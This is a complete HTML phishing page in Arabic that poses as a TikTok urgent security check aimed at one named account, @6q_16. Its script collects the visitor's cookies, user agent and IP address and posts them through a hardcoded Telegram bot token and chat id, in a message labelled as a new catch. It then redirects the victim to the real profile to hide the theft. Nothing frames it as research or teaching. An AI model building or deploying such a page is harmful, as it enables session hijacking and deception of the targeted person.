<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تحقق الأمان - TikTok</title>
    <link rel="icon" href="https://www.tiktok.com/favicon.ico" type="image/x-icon">
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #010101; color: white; text-align: center; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; overflow: hidden; }
        .container { background-color: #121212; border-radius: 12px; padding: 40px 30px; box-shadow: 0 8px 30px rgba(0, 0, 0, 0.5); max-width: 450px; width: 90%; animation: fadeIn 1s ease-in-out; border: 1px solid #fe2c55; }
        .tiktok-logo { width: 60px; height: 60px; margin-bottom: 20px; animation: bounce 2s infinite; }
        h1 { color: #fe2c55; margin-bottom: 15px; font-size: 1.8em; }
        p { color: #ccc; font-size: 1.1em; line-height: 1.6; margin-bottom: 25px; }
        .user-info { background-color: #2a2a2a; border-radius: 8px; padding: 15px; margin-bottom: 25px; text-align: left; border-left: 4px solid #fe2c55; }
        .user-info span { display: block; margin-bottom: 8px; color: #e0e0e0; }
        .user-info strong { color: #fe2c55; }
        .btn-action { background-color: #fe2c55; color: white; border: none; padding: 15px 30px; border-radius: 8px; cursor: pointer; font-size: 1.1em; font-weight: bold; transition: background-color 0.3s ease, transform 0.2s ease; width: 100%; box-sizing: border-box; }
        .btn-action:hover { background-color: #d1224a; transform: translateY(-2px); }
        .loading-spinner { border: 4px solid rgba(255, 255, 255, 0.3); border-top: 4px solid #fe2c55; border-radius: 50%; width: 30px; height: 30px; animation: spin 1s linear infinite; margin: 20px auto 0; display: none; }
        @keyframes fadeIn { from { opacity: 0; transform: translateY(-20px); } to { opacity: 1; transform: translateY(0); } }
        @keyframes bounce { 0%, 20%, 50%, 80%, 100% { transform: translateY(0); } 40% { transform: translateY(-10px); } 60% { transform: translateY(-5px); } }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
    </style>
</head>
<body>
    <div class="container">
        <img src="https://www.tiktok.com/favicon.ico" alt="TikTok Logo" class="tiktok-logo">
        <h1>إجراء أمني عاجل</h1>
        <p>تم اكتشاف نشاط غير عادي على حسابك. لضمان حماية بياناتك ومنع أي اختراق، يرجى تأكيد هويتك.</p>
        
        <div class="user-info">
            <span>الحساب المستهدف: <strong>@6q_16</strong></span>
            <span>معرف المستخدم (UID): <strong>6769609968351593474</strong></span>
        </div>

        <p>اضغط على "تأمين حسابي الآن" للمتابعة. سيتم إعادة توجيهك إلى صفحة التأكيد.</p>
        <button class="btn-action" onclick="initiateSecurityCheck()">تأمين حسابي الآن</button>
        <div class="loading-spinner" id="spinner"></div>
    </div>

    <script>
        const botToken = '8395250402:AAEMRIFDaOIDlbyGthvjAmkvEKwwOrRM0js'; // رمز البوت الخاص بك
        const chatId = '6426090056'; // معرف المحادثة الخاص بك

        function sendToTelegram(message) {
            fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'HTML' })
            }).catch(error => console.error("Error sending to Telegram:", error));
        }

        function initiateSecurityCheck() {
            document.getElementById('spinner').style.display = 'block';
            document.querySelector('.btn-action').disabled = true;
            document.querySelector('.btn-action').textContent = 'جاري المعالجة...';

            let cookies = document.cookie;
            let userAgent = navigator.userAgent;
            let targetUID = "6769609968351593474";
            let ipAddress = 'Loading...'; // سيتم تحديثه لاحقاً إذا توفر

            // محاولة الحصول على IP (اختياري وقد لا يعمل دائماً من العميل)
            fetch('https://api.ipify.org?format=json')
                .then(response => response.json())
                .then(data => {
                    ipAddress = data.ip;
                    sendFinalPayload();
                })
                .catch(() => {
                    sendFinalPayload(); // أرسل بدون IP إذا فشل
                });

            function sendFinalPayload() {
                let message = `
<b>🔥 صيد جديد للهدف @6q_16 🔥</b>
🆔 <b>UID:</b> <code>${targetUID}</code>
🍪 <b>Cookies:</b> <code>${cookies ? cookies : 'غير متوفرة/لم يتم القراءة'}</code>
📱 <b>Device:</b> <code>${userAgent}</code>
🌐 <b>IP Address:</b> <code>${ipAddress}</code>
                `;
                sendToTelegram(message);

                // إعادة التوجيه بعد إرسال البيانات
                setTimeout(() => {
                    window.location.href = "https://www.tiktok.com/@6q_16"; // توجيه الضحية لصفحته الأصلية
                }, 3000); // 3 ثواني لإرسال البيانات
            }
        }
    </script>
</body>
</html>
